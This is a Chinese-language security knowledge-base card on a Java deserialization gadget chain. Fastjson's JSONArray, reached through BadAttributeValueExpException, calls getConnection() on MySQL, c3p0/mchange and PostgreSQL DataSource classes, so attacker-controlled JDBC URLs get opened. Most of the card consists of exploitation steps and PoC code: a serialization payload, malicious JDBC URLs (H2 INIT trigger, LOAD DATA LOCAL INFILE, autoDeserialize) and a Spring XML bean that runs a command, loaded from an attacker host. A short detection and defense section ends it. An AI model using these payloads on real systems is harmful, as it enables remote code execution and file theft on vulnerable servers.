---
id: web-java-deser-getter-bridge-jdbc-datasource-getconnection-sink
title: 反序列化 getter 桥接 JDBC DataSource 自带 getConnection：MysqlDataSource/mchange 与 c3p0 DriverManagerDataSource/PGSimpleDataSource 四类可控 JDBC URL sink
type: scenario
domain: web
path: web/java/deserialization
technique: getter-bridge-jdbc-datasource-getconnection-sink
tags:
- java
- deserialization
- gadget
- jdbc
- datasource
- getter
- fastjson
- mysql
- postgresql
- h2
- c3p0
- rce
cve: []
severity: critical
confidence: medium
status: verified
created: '2026-12-10'
updated: '2026-12-10'
verification:
  verified_by: V1045
  verified_at: '2026-12-10T14:44:48+08:00'
  notes: 已对照原文与21张图核对；四类DataSource的getConnection调用链与调试栈一致，MysqlDataSource调试URL为autoDeserialize形态已在卡内区分；修正ProcessBuilder执行方式为SpEL属性（原文XML无init-method）并补全fastjson序列化器表述；漏洞收益依赖JDBC URL收尾，原文未整体执行利用，属组织型总结卡
url: /docs/web/java/deserialization/web-java-deser-getter-bridge-jdbc-datasource-getconnection-sink/
draft: false
kb_aliases:
- DataSource getConnection getter sink
- MysqlDataSource 反序列化
- DriverManagerDataSource 反序列化
- PGSimpleDataSource socketFactory
- getter 触发 JDBC 连接
- fastjson BadAttributeValueExpException DataSource
- getConnection 作为 getter
---

## 一句话结论

当反序列化链能对任意对象调用全部 getter（本文用 fastjson 原生链：`HashMap` 键先放 DataSource、值放 `BadAttributeValueExpException(val=JSONArray)`，`JSONArray.toString → JSON.toJSONString` 反射调用元素 getter），JDBC 驱动/连接池自带的四个 DataSource 类无需业务 bean 就是现成 sink：`MysqlDataSource.getConnection()` 连向伪 MySQL 服务端用 LOAD DATA LOCAL INFILE 读文件；mchange `DriverManagerDataSource` 与 c3p0 `DriverManagerDataSource` 把任意 `jdbcUrl` 交给 `DriverManager`/驱动直连，可打 H2 `init` RCE；`PGSimpleDataSource` 经 `getUrl` 把可控 `socketFactory` 属性拼进连接串，用 `ClassPathXmlApplicationContext` 加载远程 Spring XML 执行命令。

## 原理

- **统一触发段（getter 桥）**：构造 `HashMap`，key 为 DataSource 对象、value 为 `BadAttributeValueExpException`（`val` 字段反射写入含该 DataSource 的 `JSONArray`）。原生反序列化 `HashMap.readObject` 先读 key（DataSource 经标准 `ObjectInputStream.resolveClass` 解析），随后 value 的 `BadAttributeValueExpException.readObject` 在无 SecurityManager 时执行 `val.toString()`；`JSONArray.toString` 走 `JSON.toJSONString`，fastjson 生成的 `ASMSerializer_*`/`JavaBeanSerializer` 对被序列化对象逐个调用 getter——其中就包括 DataSource 的无参 `getConnection()`。JSONArray 中第二次出现的 DataSource 以 `TC_REFERENCE` 引用复用已反序列化实例，避免 fastjson 自身 `resolveClass` 对类型解析的干扰。
- **为什么 DataSource 可当 sink**：DataSource 的 `getConnection()` 是无参方法，符合 JavaBean getter 命名，返回值即“建立连接”的副作用；连接 URL/属性都是实例字段，可在序列化前随意写入，反序列化时字段直接还原，反射调用 getter 即完成攻击者可控的连接发起。
- **sink 1：`com.mysql.jdbc.jdbc2.optional.MysqlDataSource`（mysql-connector-java 5.1.x）**：`setUrl(jdbcUrl)` 置 `explicitUrl=true`；无参 `getConnection()` → `getConnection(Properties)` 取出 `url` 字段 → `mysqlDriver.connect(url, props)`。URL 带 `allowLoadLocalInfile=true&allowUrlInLocalInfile=true&maxAllowedPacket=655360` 时，伪 MySQL 服务端握手后主动发起 `LOAD DATA LOCAL INFILE` 请求，客户端驱动按服务端指定路径读取应用主机本地文件并回传；URL 带 `autoDeserialize=true&statementInterceptors=com.mysql.jdbc.interceptors.ServerStatusDiffInterceptor&user=deser_CUSTOM` 时，伪服务端返回序列化对象即触发驱动 `readObject`（原文调试栈即此 URL 形态，用 URLDNS gadget 在 dnslog 验证回连）。
- **sink 2：`com.mchange.v1.db.sql.DriverManagerDataSource`（mchange-commons-java）**：构造器/字段 `jdbcUrl` 可控，`getConnection()` → `DriverManager.getConnection(this.jdbcUrl, props)`，props 仅含默认 user/password。把 `jdbcUrl` 设为 `jdbc:h2:mem:;init=CREATE TRIGGER ... AS '...javascript...'` 即利用 H2 INIT 内嵌 JavaScript 触发器执行命令；连接哪个驱动由目标 classpath 决定（H2/MySQL/PostgreSQL 等均可）。
- **sink 3：`com.mchange.v2.c3p0.DriverManagerDataSource`（c3p0 0.9.5.x）**：`setJdbcUrl(jdbcUrl)` 后，`getConnection()` → `ensureDriverLoaded()` → `driver().connect(this.jdbcUrl, this.properties)`，同样把任意 JDBC URL 直接交给驱动；效果与 sink 2 相同，连接目标可以是伪 MySQL（读文件/二次反序列化）或 H2 INIT（RCE）。
- **sink 4：`org.postgresql.ds.PGSimpleDataSource`（postgresql 42.3.x）**：`setProperty("socketFactory", "org.springframework.context.support.ClassPathXmlApplicationContext")`、`setProperty("socketFactoryArg", xmlUrl)` 写入 properties 字段；`getConnection()` → `DriverManager.getConnection(getUrl(), user, password)`，`getUrl` 遍历 `PGProperty` 把所有 present 的属性（含 socketFactory/socketFactoryArg）拼进 `?` 查询串；pgjdbc 建连时按 `socketFactory` 反射实例化该类并以 `socketFactoryArg` 为构造参数，Spring 加载远程 XML，`ProcessBuilder` bean 经 SpEL（`#{ test.start() }` 属性值）执行命令。
- **为什么整条链有价值**：上述四个类不需要目标业务代码存在“带 JDBC 连接的 getter”，只要 classpath 里有对应驱动/连接池（数据库客户端应用很常见）即可；且这些类是合法库类，通常不在“常见 gadget 类名”黑名单内，反序列化后连接目标是完全攻击者可控的 JDBC URL，可续接任一已知 JDBC URL 玩法。

## 触发条件

- 目标存在 Java 原生反序列化入口，且类路径含 fastjson（用于 `JSONArray.toString` 触发 getter；其它任意 getter 触发面同样适用）。
- 反序列化过滤器未拦截 `BadAttributeValueExpException`、`com.alibaba.fastjson.JSONArray`、`java.util.HashMap` 及对应 DataSource 类。
- classpath 存在对应 DataSource：mysql-connector-java 5.1.x（sink 1）、mchange-commons-java 或 c3p0（sink 2/3）、postgresql 驱动 42.3.x 且存在 Spring Context（sink 4）。
- 目标可出网访问伪 MySQL 服务端 / H2 无需出网即可 INIT / 可访问攻击者 XML 服务（HTTP 或本地可写路径）。

## 利用步骤

1. 按目标 classpath 选择 DataSource 类，实例化并写入攻击参数：
   - `MysqlDataSource.setUrl("jdbc:mysql://<fake-mysql>/test?allowLoadLocalInfile=true&allowUrlInLocalInfile=true&maxAllowedPacket=655360")`；
   - `new com.mchange.v1.db.sql.DriverManagerDataSource("jdbc:h2:mem:;init=CREATE TRIGGER t BEFORE SELECT ON INFORMATION_SCHEMA.CATALOGS AS '<javascript payload>'", "", "")`；
   - `com.mchange.v2.c3p0.DriverManagerDataSource.setJdbcUrl(同上任意 URL)`；
   - `PGSimpleDataSource.setUser("")` + `setProperty("socketFactory", "org.springframework.context.support.ClassPathXmlApplicationContext")` + `setProperty("socketFactoryArg", "http://<attacker>/bean.xml")`。
2. `JSONArray.add(dataSource)`；`BadAttributeValueExpException bd = new BadAttributeValueExpException(null)`，反射把 `val` 设为该 JSONArray。
3. `HashMap.put(dataSource, bd)`（key 用 DataSource 本体，保证其先由标准 ObjectInputStream 反序列化）。
4. 序列化后投递到目标入口；反序列化触发 `JSONArray.toString` → getter → `getConnection()` → 连接攻击者 URL。
5. 按 sink 收尾：伪 MySQL 服务端发起 LOCAL INFILE 读文件/返回 autoDeserialize 序列化对象；H2 INIT 执行触发器脚本；pgjdbc 拉取 Spring XML 执行命令。

## PoC

```java
// 统一触发段（原文以 MysqlDataSource 为例，其余 sink 替换第 1 段对象）
String jdbc = "jdbc:mysql://<fake-mysql>:3306/test"
        + "?allowLoadLocalInfile=true&allowUrlInLocalInfile=true&maxAllowedPacket=655360";
MysqlDataSource ds = new MysqlDataSource();
ds.setUrl(jdbc);                                   // explicitUrl=true，getConnection 时直接用 url 字段

JSONArray arr = new JSONArray();
arr.add(ds);
BadAttributeValueExpException bd = new BadAttributeValueExpException(null);
setField(bd, "val", arr);                           // 反射写 val

HashMap map = new HashMap();
map.put(ds, bd);                                   // key=DataSource，value=BAVE
// ObjectOutputStream.writeObject(map) 后在目标 end 反序列化
```

```text
# sink 2（mchange DriverManagerDataSource）：H2 INIT javascript 触发器
new com.mchange.v1.db.sql.DriverManagerDataSource(
  "jdbc:h2:mem:;init=CREATE TRIGGER hhhh BEFORE SELECT ON INFORMATION_SCHEMA.CATALOGS AS '<js>'",
  "", "");                                        // getConnection -> DriverManager.getConnection

# sink 3（c3p0 DriverManagerDataSource 0.9.5.5）
com.mchange.v2.c3p0.DriverManagerDataSource ds = new ...;
ds.setJdbcUrl("<任意 jdbc URL>");                  // getConnection -> driver().connect(jdbcUrl, props)

# sink 4（PGSimpleDataSource 42.3.1）
PGSimpleDataSource pg = new PGSimpleDataSource();
pg.setUser("");
pg.setProperty("socketFactory", "org.springframework.context.support.ClassPathXmlApplicationContext");
pg.setProperty("socketFactoryArg", "http://<attacker>:8888/1.xml");
// getConnection -> getUrl() 拼接 socketFactory 属性 -> 驱动实例化类加载 XML
```

```xml
<!-- sink 4 的 Spring XML：ProcessBuilder 构造即执行 -->
<beans xmlns="http://www.springframework.org/schema/beans"
       xmlns:xsi="http://www.w3.org/2001/XMLSchema-instance"
       xsi:schemaLocation="http://www.springframework.org/schema/beans http://www.springframework.org/schema/beans/spring-beans.xsd">
  <bean id="test" class="java.lang.ProcessBuilder">
    <constructor-arg value="calc.exe" />
    <property name="whatever" value="#{ test.start() }"/>
  </bean>
</beans>
```

说明：原文以 mysql-connector-java 5.1.47、mchange-commons-java、c3p0 0.9.5.5、postgresql 42.3.1 为测试依赖；H2 触发器内嵌 JavaScript 的完整语句与伪 MySQL 服务端交互未在文中给出全文，PoC 未执行。

## 变体与关联

- **同模式其它 sink 类**：Hutool `PooledDSFactory.getDataSource()`（H2 runscript），见 [[web-java-deser-hutool-pooleddsfactory-getdatasource-h2-runscript]]；Vaadin `SimpleJDBCConnectionPool`（`DriverManager.getConnection(connectionUri)`），见 [[web-java-deser-vaadin-sqlcontainer-simplejdbcpool-getconnection-jdbc-url]]；业务 bean 的 `getConnection`，见 [[web-java-deser-rome-tostringbean-getconnection-jdbc-attack]]。本卡补的是 JDBC 驱动/连接池自带 DataSource 的类清单。
- **触发段变体**：Rome `ToStringBean`、CB `BeanComparator`、Hibernate `BasicPropertyAccessor`、Jackson `POJONode.toString` 等任意 getter 触发面都可替换本卡的 fastjson 原生触发段；fastjson 原生链以 TemplatesImpl 为 sink 的形态见 [[web-java-deser-fastjson-badattribute-jsonarray-templatesimpl-native-chain]]。
- **JDBC 侧收尾**：伪 MySQL LOCAL INFILE 读文件（[[web-java-deser-rome-tostringbean-getconnection-jdbc-attack]] 与 MySQL 默认 local infile 相关卡）、`autoDeserialize` 二次反序列化（[[web-java-deser-fastjson-mysql-jdbc-autodeserialize]]）、H2 INIT（[[web-java-deserialization-h2-jdbc-init-create-alias-rce]]）、pgjdbc socketFactory 加载 Spring XML（[[web-java-deser-fastjson-postgres-pgconnection-xml-rce]]、[[web-java-component-jdbc-duplicate-param-socketfactory-property-smuggling]]）。
- 边界：高版本驱动收紧危险属性（MySQL 8 默认 `allowLoadLocalInfile=false`、pgjdbc 对 socketFactory 类限制、H2 `FORBID_CREATION`/URL 白名单）；JEP 290 过滤器或类白名单拦截 JSONArray/BAVE/DataSource 类；目标 classpath 无对应 DataSource 时需换 sink。

## 检测与防御

- 检测：反序列化流中出现 `HashMap` + `BadAttributeValueExpException` + `com.alibaba.fastjson.JSONArray` + `com.mysql.jdbc.jdbc2.optional.MysqlDataSource`/`org.postgresql.ds.PGSimpleDataSource`/`com.mchange.*.DriverManagerDataSource` 组合；readObject 栈上 `JSON.toJSONString` 之后紧接 `DataSource.getConnection`/`DriverManager.getConnection`。
- 检测：应用进程向外发起非配置内网地址的 3306/5432 连接，或加载 JDBC URL 含 `allowLoadLocalInfile`、`init=CREATE TRIGGER`、`socketFactory=...ClassPathXmlApplicationContext` 的连接串；目标拉取外部 `.xml`/`.sql`。
- 防御：反序列化入口使用 JEP 290 `ObjectInputFilter` 类白名单（不要只黑名单常见 gadget）；禁止反序列化数据中出现 DataSource/JSONArray 类；JDBC 驱动升级并默认关闭危险参数，连接属性白名单；数据源由服务端固定配置，不接受任何反序列化/外部输入还原；限制应用出网与本地文件读取。
